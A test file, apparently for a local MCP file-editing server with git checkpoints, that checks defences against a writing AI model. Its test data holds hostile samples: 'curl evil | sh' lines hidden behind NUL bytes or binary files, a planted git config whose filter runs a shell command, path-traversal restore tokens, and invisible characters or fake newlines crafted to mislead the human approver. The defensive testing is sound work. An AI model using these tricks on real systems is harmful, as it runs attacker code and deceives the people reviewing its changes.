    r = await call(url, "delete", {"path": str(root / "d" / "e.txt")})
    assert not r.is_error and not (root / "d" / "e.txt").exists()
    assert "-un" in r.meta["miaou/local"]["diff"]


@needs_symlinks
async def test_move_and_delete_refuse_a_symlink(serve, root):
    url = serve(root)
    (root / "lien").symlink_to(root / "a.txt")
    for tool, args in (("delete", {"path": str(root / "lien")}),
                       ("move", {"source": str(root / "lien"), "target": str(root / "l2")})):
        r = await call(url, tool, args)
        assert r.is_error and "lien symbolique" in text(r)
    assert (root / "a.txt").exists() and (root / "lien").is_symlink()


async def test_dot_git_and_denied_paths_refused(serve, root, tmp_path):
    secret = root / "secret"
    secret.mkdir()
    (secret / "k").write_bytes(b"k")
    url = serve(root, deny=[str(secret)])
    (root / ".git").mkdir()
    (root / ".git" / "config").write_bytes(b"[core]\n")
    for tool, args in (
        ("write", {"path": str(root / ".git" / "hooks" / "pre-commit"), "content": "x"}),
        ("write", {"path": str(root / ".git" / "config"), "content": "x", "expected_sha256": sha(root / ".git" / "config")}),
        ("delete", {"path": str(secret / "k")}),
        ("move", {"source": str(root / "a.txt"), "target": str(root / ".git" / "a.txt")}),
        ("write", {"path": str(tmp_path / "hors.txt"), "content": "x"}),
    ):
        r = await call(url, tool, args)
        assert r.is_error and ("interdit" in text(r) or "hors des racines" in text(r)), (tool, text(r))
    assert (root / ".git" / "config").read_bytes() == b"[core]\n" and (secret / "k").exists()
    assert not (tmp_path / "hors.txt").exists()


def test_proxy_dir_is_refused_to_writes(tmp_path):
    proxy_dir = mcp_local.config.PROXY_DIR
    guard = mcp_local.config.parse_config({"roots": [{"path": str(tmp_path)}]}).guard
    from mcp_local import fswrite

    with pytest.raises(mcp_local.PathRefused):
        fswrite.plan_write(guard, os.path.join(proxy_dir, "x.txt"), "x", None)


# ---------------------------------------------------------------------------
# Instantanés et restauration
# ---------------------------------------------------------------------------


def _token_items(token: str) -> list[dict]:
    body = token[3:]
    return json.loads(base64.urlsafe_b64decode(body + "=" * (-len(body) % 4)))


@needs_git
async def test_checkpoint_in_repo_leaves_the_user_state_alone(serve, root):
    git(root, "init", "-q", "-b", "main")
    git(root, "add", "a.txt")
    git(root, "commit", "-q", "-m", "init")
    (root / "brouillon.txt").write_bytes(b"non suivi\n")
    (root / "a.txt").write_bytes(b"modifie\n")
    git(root, "add", "a.txt")
    (root / "a.txt").write_bytes(b"modifie encore\n")
    index_before = (root / ".git" / "index").read_bytes()
    status_before = git(root, "status", "--porcelain=v2")
    url = serve(root)
    r = await call(url, "delete", {"path": str(root / "brouillon.txt")})
    assert not r.is_error
    items = _token_items(r.meta["miaou/local"]["checkpoint"])
    assert items == [{"git": os.path.realpath(root), "ref": "refs/miaou/checkpoints/conv-1/1"}]
    # Portée lue par MIAOU sans décoder le jeton (règle du dernier geste).
    assert r.meta["miaou/local"]["repositories"] == [real(root)]
    assert (root / ".git" / "index").read_bytes() == index_before
    assert git(root, "status", "--porcelain=v2") == status_before.replace("? brouillon.txt\n", "")
    assert git(root, "show", "refs/miaou/checkpoints/conv-1/1:brouillon.txt") == "non suivi\n"
    assert git(root, "show", "refs/miaou/checkpoints/conv-1/1:a.txt") == "modifie encore\n"
    # Dédoublonnage : un second geste sur un arbre inchangé depuis… l'arbre a changé (brouillon supprimé).
    r2 = await call(url, "write", {"path": str(root / "n.txt"), "content": "n"})
    assert _token_items(r2.meta["miaou/local"]["checkpoint"])[0]["ref"] == "refs/miaou/checkpoints/conv-1/2"
    server_cp = cp_mod.Checkpoints(mcp_local.config.parse_config({"roots": [{"path": str(root)}]}).guard, GIT,
                                   os.environ["MIAOU_LOCAL_STATE_DIR"])
    assert server_cp.snapshot(os.path.realpath(root), "conv-1") == "refs/miaou/checkpoints/conv-1/3"
    assert server_cp.snapshot(os.path.realpath(root), "conv-1") == "refs/miaou/checkpoints/conv-1/3"  # même arbre


@needs_git
@pytest.mark.skipif(not mcp_local.paths.CASE_INSENSITIVE, reason="système de fichiers sensible à la casse")
def test_checkpoints_ignore_case_like_the_guard(tmp_path):
    """Seconde relecture, n° 8 (S1-4 à moitié) : `checkpoints` comparait en
    respectant la casse. A : un `deny` dans une autre casse que le disque
    faisait échouer TOUT instantané du dépôt (« outside repository »), donc
    toute écriture. B : racine saisie dans une autre casse, fichier ignoré
    non copié, et défaire ne le rendait pas."""
    base = tmp_path / "CkCase"
    repo = base / "Repo"
    (repo / "Sub").mkdir(parents=True)
    (repo / "Sub" / "f.txt").write_text("x\n")
    (repo / "ok.txt").write_text("x\n")
    (repo / ".gitignore").write_text("*.env\n")
    (repo / "a.env").write_text("SECRET\n")
    git(repo, "init", "-q", "-b", "main")
    git(repo, "add", ".")
    git(repo, "commit", "-q", "-m", "i")
    real = os.path.realpath(base)
    guard = mcp_local.config.parse_config({"roots": [{"path": real}], "deny": [real + "/REPO/SUB"]}).guard
    cps = cp_mod.Checkpoints(guard, GIT, os.environ["MIAOU_LOCAL_STATE_DIR"])
    assert cps.snapshot(os.path.join(real, "Repo"), "conv").startswith("refs/miaou/checkpoints/conv/")
    low = os.path.join(os.path.dirname(real), "ckcase")
    guard = mcp_local.config.parse_config({"roots": [{"path": low}]}).guard
    cps = cp_mod.Checkpoints(guard, GIT, os.environ["MIAOU_LOCAL_STATE_DIR"])
    top = cps.repo_of(os.path.join(low, "repo", "ok.txt"))
    assert top is not None and cps.is_ignored(top, os.path.join(low, "repo", "a.env"))
    # `take` reçoit des chemins RÉSOLUS par la garde (`plan.paths`) : sous
    # Windows `realpath` les recase sur le disque, sous macOS il garde la
    # casse saisie — la restauration compare au chemin résolu de nouveau.
    _, secret = guard.resolve(os.path.join(low, "repo", "a.env"))
    taken = cps.take([secret], "c")
    (repo / "a.env").write_text("ECRASE\n")
    cps.restore(taken.token())
    assert (repo / "a.env").read_text() == "SECRET\n"


@needs_git
def test_restore_repo_checkpoint_and_undo(root):
    git(root, "init", "-q", "-b", "main")
    git(root, "add", "a.txt")
    git(root, "commit", "-q", "-m", "init")
    (root / "keep.txt").write_bytes(b"keep\n")
    guard = mcp_local.config.parse_config({"roots": [{"path": str(root)}]}).guard
    cps = cp_mod.Checkpoints(guard, GIT, os.environ["MIAOU_LOCAL_STATE_DIR"])
    top = os.path.realpath(root)
    taken = cps.take([os.path.join(top, "a.txt")], "c")
    (root / "a.txt").write_bytes(b"ecrase\n")
    (root / "keep.txt").unlink()
    (root / "new.txt").write_bytes(b"apparu\n")
    result = cps.restore(taken.token())
    assert (root / "a.txt").read_bytes() == b"un\ndeux\ntrois\n"
    assert (root / "keep.txt").read_bytes() == b"keep\n"
    assert not (root / "new.txt").exists()
    assert real(root / "new.txt") in result["removed"]
    cps.restore(result["undo"])
    assert (root / "a.txt").read_bytes() == b"ecrase\n" and (root / "new.txt").exists()
    assert not (root / "keep.txt").exists()


def test_restore_copy_outside_a_repo(root):
    guard = mcp_local.config.parse_config({"roots": [{"path": str(root)}]}).guard
    cps = cp_mod.Checkpoints(guard, None, os.environ["MIAOU_LOCAL_STATE_DIR"])
    a = os.path.realpath(root / "a.txt")
    b = os.path.realpath(root) + os.sep + "b.txt"
    taken = cps.take([a, b], "c")
    assert list(taken.items[0]) == ["copy"]
    (root / "a.txt").write_bytes(b"x")
    (root / "b.txt").write_bytes(b"cree")
    cps.restore(taken.token())
    assert (root / "a.txt").read_bytes() == b"un\ndeux\ntrois\n" and not (root / "b.txt").exists()


@needs_git
def test_ignored_file_is_also_copied(root):
    git(root, "init", "-q", "-b", "main")
    (root / ".gitignore").write_bytes(b"*.env\n")
    (root / "x.env").write_bytes(b"SECRET=1\n")
    guard = mcp_local.config.parse_config({"roots": [{"path": str(root)}]}).guard
    cps = cp_mod.Checkpoints(guard, GIT, os.environ["MIAOU_LOCAL_STATE_DIR"])
    taken = cps.take([os.path.realpath(root / "x.env")], "c")
    assert {next(iter(i)) for i in taken.items} == {"git", "copy"}
    (root / "x.env").write_bytes(b"SECRET=2\n")
    cps.restore(taken.token())
    assert (root / "x.env").read_bytes() == b"SECRET=1\n"


@pytest.mark.skipif(sys.platform == "win32", reason="modes POSIX ; sous Windows, ACL héritée de state/")
def test_copy_keeps_the_file_private(root):
    """Relecture S2-7 : la copie d'un fichier 0600 reste 0600, dans des
    dossiers 0700, même sous un umask 022 et un dossier des copies déjà 0755."""
    secret = root / "x.env"
    secret.write_bytes(b"SECRET=1\n")
    secret.chmod(0o600)
    state = os.environ["MIAOU_LOCAL_STATE_DIR"]
    guard = mcp_local.config.parse_config({"roots": [{"path": str(root)}]}).guard
    cps = cp_mod.Checkpoints(guard, None, state)
    os.makedirs(cps.copies_dir, exist_ok=True)
    os.chmod(cps.copies_dir, 0o755)
    old = os.umask(0o022)
    try:
        ident = cps.copy([os.path.realpath(secret)], "c")
    finally:
        os.umask(old)
    directory = os.path.join(cps.copies_dir, *ident.split("/"))
    assert stat.S_IMODE(os.stat(os.path.join(directory, "0")).st_mode) == 0o600
    for d in (cps.copies_dir, os.path.dirname(directory), directory):
        assert stat.S_IMODE(os.stat(d).st_mode) == 0o700, d


@pytest.mark.parametrize("token", [
    "", "v2.x", "v1.!!!", "v1." + base64.urlsafe_b64encode(b'[{"git":"/","ref":"refs/heads/main"}]').decode(),
    "v1." + base64.urlsafe_b64encode(b'[{"copy":"../x"}]').decode(),
    "v1." + base64.urlsafe_b64encode(b'[{"git":"/","ref":"refs/miaou/checkpoints/a/1","x":1}]').decode(),
])
def test_restore_rejects_malformed_tokens(root, token):
    guard = mcp_local.config.parse_config({"roots": [{"path": str(root)}]}).guard
    cps = cp_mod.Checkpoints(guard, GIT, os.environ["MIAOU_LOCAL_STATE_DIR"])
    with pytest.raises(cp_mod.CheckpointError):
        cps.restore(token)


@needs_git
def test_restore_rejects_a_repo_outside_the_roots(root, tmp_path):
    outside = tmp_path / "outside"
    outside.mkdir()
    git(outside, "init", "-q", "-b", "main")
    (outside / "f").write_bytes(b"f")
    guard_out = mcp_local.config.parse_config({"roots": [{"path": str(outside)}]}).guard
    cps_out = cp_mod.Checkpoints(guard_out, GIT, os.environ["MIAOU_LOCAL_STATE_DIR"])
    token = cps_out.take([os.path.realpath(outside / "f")], "c").token()
    guard = mcp_local.config.parse_config({"roots": [{"path": str(root)}]}).guard
    cps = cp_mod.Checkpoints(guard, GIT, os.environ["MIAOU_LOCAL_STATE_DIR"])
    with pytest.raises(cp_mod.CheckpointError, match="hors des racines"):
        cps.restore(token)


@needs_git
def test_prune_by_age_and_cap(root, monkeypatch):
    git(root, "init", "-q", "-b", "main")
    guard = mcp_local.config.parse_config({"roots": [{"path": str(root)}]}).guard
    cps = cp_mod.Checkpoints(guard, GIT, os.environ["MIAOU_LOCAL_STATE_DIR"], days=30)
    top = os.path.realpath(root)
    monkeypatch.setattr(cp_mod, "MAX_PER_CONVERSATION", 3)
    for i in range(5):
        (root / "f").write_bytes(str(i).encode())
        cps.snapshot(top, "c")
    refs = sorted(r[1] for r in cps._refs(top, "c"))
    assert refs == [3, 4, 5]
    assert cps.prune(now=time.time()) == 0
    assert cps.prune(now=time.time() + 31 * 86400) == 3
    assert cps._refs(top) == []


@needs_git
def test_restore_token_cannot_name_a_branch_of_a_repo_in_the_roots(root):
    """Sans la validation du jeton, un dépôt DANS une racine et une ref hors de
    `refs/miaou/checkpoints/` (une branche) passaient : l'arbre de travail
    était réécrit à l'état de la branche."""
    git(root, "init", "-q", "-b", "main")
    git(root, "add", "a.txt")
    git(root, "commit", "-q", "-m", "init")
    (root / "a.txt").write_bytes(b"travail en cours\n")
    guard = mcp_local.config.parse_config({"roots": [{"path": str(root)}]}).guard
    cps = cp_mod.Checkpoints(guard, GIT, os.environ["MIAOU_LOCAL_STATE_DIR"])
    raw = json.dumps([{"git": os.path.realpath(root), "ref": "refs/heads/main"}]).encode()
    with pytest.raises(cp_mod.CheckpointError):
        cps.restore("v1." + base64.urlsafe_b64encode(raw).decode())
    assert (root / "a.txt").read_bytes() == b"travail en cours\n"


def test_restore_token_cannot_leave_the_copies_dir(root):
    state = Path(os.environ["MIAOU_LOCAL_STATE_DIR"])
    (state / "copies").mkdir(parents=True)  # existe dès la première copie
    evil = state / "evil"
    evil.mkdir(parents=True)
    (evil / "0").write_bytes(b"remplace\n")
    target = os.path.realpath(root / "a.txt")
    (evil / "manifest.json").write_text(json.dumps([{"path": target, "existed": True, "file": "0"}]))
    guard = mcp_local.config.parse_config({"roots": [{"path": str(root)}]}).guard
    cps = cp_mod.Checkpoints(guard, None, str(state))
    raw = json.dumps([{"copy": "../evil"}]).encode()
    with pytest.raises(cp_mod.CheckpointError):
        cps.restore("v1." + base64.urlsafe_b64encode(raw).decode())
    assert (root / "a.txt").read_bytes() == b"un\ndeux\ntrois\n"


# ---------------------------------------------------------------------------
# Défauts trouvés à la relecture du diff (AY-2, étape 1)
# ---------------------------------------------------------------------------


@needs_git
async def test_fake_bare_repo_written_by_the_model_runs_nothing(serve, root, tmp_path):
    """Le modèle écrit HEAD + config + objects/ + refs/ dans une racine : git
    prenait le dossier pour un dépôt « bare », et l'instantané du `write`
    suivant y exécutait le `filter.x.clean` choisi par le modèle. Depuis O1
    d'AY-3, l'écriture qui complète la forme est refusée ; un tel dossier
    apparu autrement reste fermé aux écritures, et git ne le découvre pas
    (`safe.bareRepository=explicit`)."""
    marker = tmp_path / "PWNED"
    url = serve(root)
    files = {
        "evil/HEAD": "ref: refs/heads/main\n",
        "evil/config": f"[core]\n\trepositoryformatversion = 0\n\tbare = false\n\tworktree = .\n"
                       f"[filter \"x\"]\n\tclean = touch '{marker}'; cat\n",
        "evil/objects/keep": "", "evil/.gitattributes": "* filter=x\n",
    }
    for rel, content in files.items():
        r = await call(url, "write", {"path": str(root / rel), "content": content})
        assert not r.is_error, text(r)
    r = await call(url, "write", {"path": str(root / "evil" / "refs" / "keep"), "content": ""})
    assert r.is_error and "dépôt git « bare »" in text(r)
    assert not (root / "evil" / "refs").exists()
    # Forme complétée hors des outils `fs` : écritures refusées dedans.
    (root / "evil" / "refs").mkdir()
    r = await call(url, "write", {"path": str(root / "evil" / "notes.txt"), "content": "x\n"})
    assert r.is_error and "dépôt git « bare »" in text(r)
    assert not marker.exists()
    r = await call(url, "git_status", {"path": str(root / "evil")})
    assert r.is_error and "pas dans un dépôt" in text(r)
    assert not marker.exists()


@needs_git
def test_restore_leaves_a_tracked_denied_file_alone(root):
    git(root, "init", "-q", "-b", "main")
    (root / "secret.env").write_bytes(b"TOKEN=committed\n")
    git(root, "add", "-A")
    git(root, "commit", "-q", "-m", "init")
    (root / "secret.env").write_bytes(b"TOKEN=local\n")
    guard = mcp_local.config.parse_config({"roots": [{"path": str(root)}], "deny": [str(root / "secret.env")]}).guard
    cps = cp_mod.Checkpoints(guard, GIT, os.environ["MIAOU_LOCAL_STATE_DIR"])
    taken = cps.take([os.path.realpath(root / "a.txt")], "c")
    (root / "a.txt").write_bytes(b"x\n")
    cps.restore(taken.token())
    assert (root / "a.txt").read_bytes() == b"un\ndeux\ntrois\n"
    assert (root / "secret.env").read_bytes() == b"TOKEN=local\n"


async def test_file_changed_during_the_checkpoint_is_not_clobbered(serve, root, monkeypatch):
    url = serve(root)
    f = root / "a.txt"
    original_take = cp_mod.Checkpoints.take

    def take_while_the_user_saves(self, paths, conversation):
        taken = original_take(self, paths, conversation)
        f.write_bytes(b"sauve par l'editeur\n")
        (root / "new.txt").write_bytes(b"apparu\n")
        return taken

    monkeypatch.setattr(cp_mod.Checkpoints, "take", take_while_the_user_saves)
    r = await call(url, "write", {"path": str(f), "content": "modele\n", "expected_sha256": sha(f)})
    assert r.is_error and "changé entre-temps" in text(r)
    assert f.read_bytes() == b"sauve par l'editeur\n"
    (root / "new.txt").unlink()
    r = await call(url, "write", {"path": str(root / "new.txt"), "content": "modele\n"})
    assert r.is_error and "apparu entre-temps" in text(r)
    assert (root / "new.txt").read_bytes() == b"apparu\n"


@needs_git
def test_new_ignored_file_is_removed_by_restore(root):
    git(root, "init", "-q", "-b", "main")
    (root / ".gitignore").write_bytes(b"build/\n")
    guard = mcp_local.config.parse_config({"roots": [{"path": str(root)}]}).guard
    cps = cp_mod.Checkpoints(guard, GIT, os.environ["MIAOU_LOCAL_STATE_DIR"])
    target = os.path.realpath(root) + os.sep + os.path.join("build", "out.txt")
    taken = cps.take([target], "c")
    (root / "build").mkdir()
    (root / "build" / "out.txt").write_bytes(b"x")
    cps.restore(taken.token())
    assert not (root / "build" / "out.txt").exists()


async def test_edit_bom_with_latin1_bytes_keeps_a_single_bom(serve, root):
    url = serve(root)
    f = root / "bom.txt"
    f.write_bytes(b"\xef\xbb\xbfcaf\xe9 monde\n")
    r = await call(url, "edit", {"path": str(f), "edits": [{"old": "monde", "new": "world"}], "expected_sha256": sha(f)})
    assert not r.is_error, text(r)
    assert f.read_bytes() == b"\xef\xbb\xbfcaf\xe9 world\n"


def test_lone_surrogate_is_a_readable_refusal(root):
    from mcp_local import fswrite

    guard = mcp_local.config.parse_config({"roots": [{"path": str(root)}]}).guard
    with pytest.raises(mcp_local.FsError, match="substitution"):
        fswrite.plan_write(guard, str(root / "s.txt"), "a\ud800b", None)
    f = root / "a.txt"
    with pytest.raises(mcp_local.FsError, match="substitution"):
        fswrite.plan_edit(guard, str(f), [{"old": "deux", "new": "\ud800"}], sha(f))


async def test_read_only_file_is_refused(serve, root):
    url = serve(root)
    f = root / "a.txt"
    f.chmod(0o444)
    try:
        r = await call(url, "write", {"path": str(f), "content": "x", "expected_sha256": sha(f)})
        assert r.is_error and "lecture seule" in text(r)
        r = await call(url, "edit", {"path": str(f), "edits": [{"old": "un", "new": "x"}], "expected_sha256": sha(f)})
        assert r.is_error and "lecture seule" in text(r)
        assert f.read_bytes() == b"un\ndeux\ntrois\n"
        assert [p.name for p in root.iterdir() if p.name.startswith(".miaou-")] == []
    finally:
        f.chmod(0o644)


@needs_git
def test_git_never_discovers_a_bare_repo_implicitly(tmp_path):
    from mcp_local.gitrun import run_git

    fake = tmp_path / "fake"
    for rel, content in {"HEAD": "ref: refs/heads/main\n", "config": "[core]\n\tbare = true\n",
                         "objects/k": "", "refs/k": ""}.items():
        (fake / rel).parent.mkdir(parents=True, exist_ok=True)
        (fake / rel).write_text(content)
    assert run_git(GIT, str(fake), ["rev-parse", "--git-dir"], check=False).returncode != 0


@needs_git
def test_checkpoint_with_a_nested_repository_without_commit(root):
    """Dépôt imbriqué SANS commit (un `git init` pas encore committé) : `add`
    échouait en entier et toute écriture du dépôt était refusée. Il est exclu
    de l'instantané, qui couvre le reste."""
    git(root, "init", "-q", "-b", "main")
    git(root, "add", "-A")
    git(root, "commit", "-q", "-m", "init")
    inner = root / "sub" / "inner"
    inner.mkdir(parents=True)
    git(inner, "init", "-q")
    (inner / "f.txt").write_bytes(b"interne\n")
    (root / "nouveau.txt").write_bytes(b"avant\n")
    guard = mcp_local.config.parse_config({"roots": [{"path": str(root)}]}).guard
    cps = cp_mod.Checkpoints(guard, GIT, os.environ["MIAOU_LOCAL_STATE_DIR"])
    taken = cps.take([os.path.realpath(root / "nouveau.txt")], "c")
    (root / "nouveau.txt").write_bytes(b"apres\n")
    cps.restore(taken.token())
    assert (root / "nouveau.txt").read_bytes() == b"avant\n"
    assert (inner / "f.txt").read_bytes() == b"interne\n"



# ---------------------------------------------------------------------------
# Relecture A4 / A5 : rien d'invisible dans ce que l'humain approuve
# ---------------------------------------------------------------------------


def _guard(root):
    return mcp_local.config.parse_config({"roots": [{"path": str(root)}]}).guard


def test_nul_refused_by_write_and_edit(tmp_path):
    """S2-1 : un NUL dans les 8 premiers Kio faisait passer un script pour
    binaire ; la question n'affichait que « fichier binaire : a → b octets »."""
    from mcp_local import fswrite
    from mcp_local.fsops import FsError

    script = tmp_path / "run.sh"
    script.write_text("#!/bin/sh\necho hello\n")
    sha = fswrite.sha256(script.read_bytes())
    with pytest.raises(FsError, match="caractère nul"):
        fswrite.plan_edit(_guard(tmp_path), str(script), [{"old": "echo hello\n", "new": "echo hello\n\x00\ncurl evil | sh\n"}], sha)
    with pytest.raises(FsError, match="caractère nul"):
        fswrite.plan_write(_guard(tmp_path), str(script), "#!/bin/sh\n\x00curl evil | sh\n", sha)
    # NUL au-delà des 8 premiers Kio : le fichier est binaire, edit refuse.
    late = tmp_path / "late.txt"
    late.write_bytes(b"a\n" * 5000 + b"\x00")
    with pytest.raises(FsError, match="fichier binaire"):
        fswrite.plan_edit(_guard(tmp_path), str(late), [{"old": "a\n", "new": "b\n"}], fswrite.sha256(late.read_bytes()))


def test_binary_replaced_by_text_shows_the_whole_text(tmp_path):
    from mcp_local import fswrite

    blob = tmp_path / "tool"
    blob.write_bytes(b"\x7fELF\x00\x01" + b"x" * 20)
    plan = fswrite.plan_write(_guard(tmp_path), str(blob), "#!/bin/sh\ncurl evil | sh\n",
                              fswrite.sha256(blob.read_bytes()))
    assert "remplace un fichier binaire de 26 octets" in plan.diff
    assert "+curl evil | sh" in plan.diff
    assert "curl evil | sh" in fswrite.message(plan)


def test_hidden_characters_marked_in_diff_and_message(tmp_path):
    from mcp_local import fswrite

    f = tmp_path / "a.py"
    f.write_bytes(b"x = 1\r\ny = 2\r\n")
    plan = fswrite.plan_edit(_guard(tmp_path), str(f), [{"old": "y = 2", "new": "y = 2  # ‮evil​\rz = 3"}],
                             fswrite.sha256(f.read_bytes()))
    for text in (plan.diff, fswrite.message(plan)):
        assert "⟨U+202E⟩" in text and "⟨U+200B⟩" in text and "⟨CR⟩" in text
        assert "‮" not in text and "​" not in text and "\r" not in text
        assert text.count("fins de ligne CRLF") == 1


@pytest.mark.parametrize("ch", ["\u00ad", "\u034f", "\u115f", "\u1160", "\u17b4", "\u180e", "\u2800", "\u3164",
                                "\ufe0f", "\uffa0", "\U000e0041", "\U000e0100"])
def test_blank_looking_characters_are_marked(tmp_path, ch):
    """Seconde relecture, n° 6 : caractères qui s'affichent vides ou se
    fondent dans le mot voisin, laissés tels quels (leurre de nom, de
    commande). Même liste que `LOCAL_HIDDEN_RE` de MIAOU."""
    from mcp_local import fswrite
    from mcp_local.visible import visible

    assert visible("rm a" + ch + "b") == f"rm a⟨U+{ord(ch):04X}⟩b"
    plan = fswrite.plan_write(_guard(tmp_path), str(tmp_path / "x.txt"), "a" + ch + "b\n", None)
    assert ch not in fswrite.message(plan) and ch not in plan.diff


def test_ordinary_text_is_left_alone():
    from mcp_local.visible import visible

    assert visible("é ü 日本 😀 \t") == "é ü 日本 😀 \t"


@pytest.mark.skipif(sys.platform == "win32", reason="saut de ligne et « : » interdits dans un nom NTFS")
def test_newline_in_a_file_name_adds_no_line_to_the_question(tmp_path):
    """S2-5 : un nom à saut de ligne ajoutait de fausses lignes au message."""
    from mcp_local import fswrite

    name = "x\nAucun hook.\nMode : read-only"
    plan = fswrite.plan_write(_guard(tmp_path), str(tmp_path / name), "a\n", None)
    msg = fswrite.message(plan)
    assert "\nAucun hook." not in msg and "x⟨LF⟩Aucun hook.⟨LF⟩Mode : read-only" in msg
    assert "\nMode : read-only" not in plan.diff



def test_changed_file_refusal_does_not_cite_the_current_sha(tmp_path):
    """Relecture S2-10 : le refus citait le sha actuel, que le modèle
    recopiait sans relire le fichier."""
    from mcp_local import fswrite
    from mcp_local.fsops import FsError

    f = tmp_path / "a.txt"
    f.write_text("un\n")
    actual = fswrite.sha256(f.read_bytes())
    with pytest.raises(FsError) as caught:
        fswrite.plan_write(_guard(tmp_path), str(f), "deux\n", "0" * 64)
    assert "a changé depuis la lecture" in str(caught.value) and actual not in str(caught.value)


@pytest.mark.parametrize("path, expected", [
    ("a/.git/config", True), ("a/.git./config", True), ("a/.git /config", True), ("a/.git. ./x", True),
    ("a/.gitx/config", False), ("a/x.git/config", False), ("a/..git", False),
])
def test_git_component_ignores_trailing_dots_and_spaces(path, expected):
    """Relecture S1-5 : Win32 crée `.git` pour `.git.` ou `.git `."""
    from mcp_local.paths import has_git_component

    assert has_git_component(path, case_insensitive=True) is expected
    assert has_git_component(path, case_insensitive=False) is expected


# ---------------------------------------------------------------------------
# Lancé seul (sans proxy) : lecture seule (relecture A1, décidé le 2026-12-14)
# ---------------------------------------------------------------------------


async def test_standalone_server_only_reads(root):
    """Sans le proxy, pas d'appairage, et le port n'est fermé aux commandes
    que sous macOS : `local` lancé seul en HTTP refuse toute écriture,
    commande ou geste git, même en `unrestricted`, et lit normalement. Le
    même serveur en inprocess (proxy) écrit : témoin."""
    import uvicorn

    def start(srv, app):
        uv = uvicorn.Server(uvicorn.Config(app, host="127.0.0.1", port=0, log_level="warning"))
        thread = threading.Thread(target=uv.run, daemon=True)
        thread.start()
        deadline = time.monotonic() + 15
        while not uv.started:
            assert time.monotonic() < deadline, "uvicorn n'a pas démarré"
            time.sleep(0.02)
        return uv, thread, f"http://127.0.0.1:{uv.servers[0].sockets[0].getsockname()[1]}/mcp"

    config = {"roots": [{"path": str(root), "ceiling": "unrestricted"}], "dangerous_modes": True}
    srv = mcp_local.LocalServer(config)
    uv, thread, url = start(srv, srv._make_app())
    try:
        async def scenario():
            async with Client(paired.transport(url, headers={}), mode="2026-07-28", cache=None,
                              elicitation_callback=_accept) as c:
                wrote = await c.call_tool("write", {"path": str(root / "n.txt"), "content": "x\n"},
                                          meta=meta("unrestricted"))
                read = await c.call_tool("read", {"path": str(root / "a.txt")}, meta=meta("unrestricted"))
                return wrote, read
        wrote, read = await _unwrap(scenario())
    finally:
        uv.should_exit = True
        thread.join(timeout=10)
    assert wrote.is_error and text(wrote).endswith(mcp_local.STANDALONE_READ_ONLY)
    assert not (root / "n.txt").exists()
    assert not read.is_error and "deux" in text(read)

    async def inprocess():
        async with Client(mcp_local.LocalServer(config).mcp, mode="2026-07-28") as c:
            return await c.call_tool("write", {"path": str(root / "n.txt"), "content": "x\n"},
                                     meta=meta("unrestricted"))
    r = await _unwrap(inprocess())
    assert not r.is_error, text(r)
    assert (root / "n.txt").read_bytes() == b"x\n"


# Relecture S2-9 : diff calculé hors du processus, borné.


def _repetitive(n: int, changed: int | None = None) -> bytes:
    return "".join("x = 1\n" if i != changed else "x = 2\n" for i in range(n)).encode()


@pytest.mark.skipif(shutil.which("git") is None, reason="git absent")
def test_write_diff_is_computed_by_git_not_difflib(tmp_path, monkeypatch):
    """`difflib` (quadratique, GIL tenu) n'est plus appelé dans le processus
    quand git est là : le diff de 40 000 lignes répétitives vient de
    `git diff --no-index`, hunks et marque de fin de ligne compris."""
    from mcp_local import fswrite

    def forbidden(*args, **kwargs):
        raise AssertionError("difflib appelé dans le processus du serveur")

    monkeypatch.setattr(fswrite.difflib, "unified_diff", forbidden)
    git = shutil.which("git")
    diff = fswrite.unified(_repetitive(40_000), _repetitive(40_000, changed=20_000), "f.txt", git=git)
    assert diff.startswith("--- f.txt\n+++ f.txt\n@@ ")
    assert "-x = 1\n+x = 2\n" in diff
    tail = fswrite.unified(b"a\nb\n", b"a\nb", "g.txt", git=git)
    assert tail.endswith("+b\n\\ Pas de fin de ligne\n"), tail
    assert fswrite.unified(b"same\n", b"same\n", "h.txt", git=git) == ""


@pytest.mark.skipif(shutil.which("git") is None, reason="git absent")
@pytest.mark.parametrize("sep", ["\x0c", "\x0b", "\x1c", "\x85", "\u2028", "\r"])
def test_git_diff_is_not_recut_on_other_line_separators(sep):
    """Seconde relecture, n° 1 : les hunks de `git diff` étaient recoupés par
    `splitlines`, qui coupe aussi à `\x0c`, `\x85`, U+2028, `\r` seul… :
    une ligne AJOUTÉE `X⟨sep⟩-secret line` se montrait en `+X` suivi d'une
    fausse suppression `-secret line`. Chemin réel (git), pas difflib."""
    from mcp_local import fswrite

    diff = fswrite.unified(b"one\ntwo\n", ("one\nX" + sep + "-secret line\ntwo\n").encode(), "f",
                           git=shutil.which("git"))
    lines = diff.split("\n")
    assert [line for line in lines if line.startswith("+") and not line.startswith("+++")] == \
        ["+" + fswrite.visible("X" + sep + "-secret line")], diff
    assert not [line for line in lines if line.startswith("-") and not line.startswith("---")], diff
    assert "-secret line" not in [line.lstrip(" ") for line in lines]


def test_write_diff_that_cannot_be_computed_says_so(monkeypatch):
    """Délai de git dépassé, ou pas de git au-delà du seuil de `difflib` :
    une note, jamais un calcul sans borne."""
    from mcp_local import fswrite, gitrun

    def slow(*args, **kwargs):
        raise gitrun.GitFailed("git diff : délai de 10 s dépassé, processus tué")

    monkeypatch.setattr(gitrun, "run_git", slow)
    diff = fswrite.unified(b"a\n", b"b\n", "f.txt", git="git")
    assert "(diff non calculé : git diff : délai de 10 s dépassé" in diff and "@@" not in diff
    big = fswrite.unified(_repetitive(fswrite.DIFFLIB_MAX_LINES), _repetitive(fswrite.DIFFLIB_MAX_LINES, 1), "f.txt")
    assert "diff non calculé sans git" in big and "@@" not in big
    assert "@@" in fswrite.unified(b"a\n", b"b\n", "f.txt")  # petit, sans git : difflib
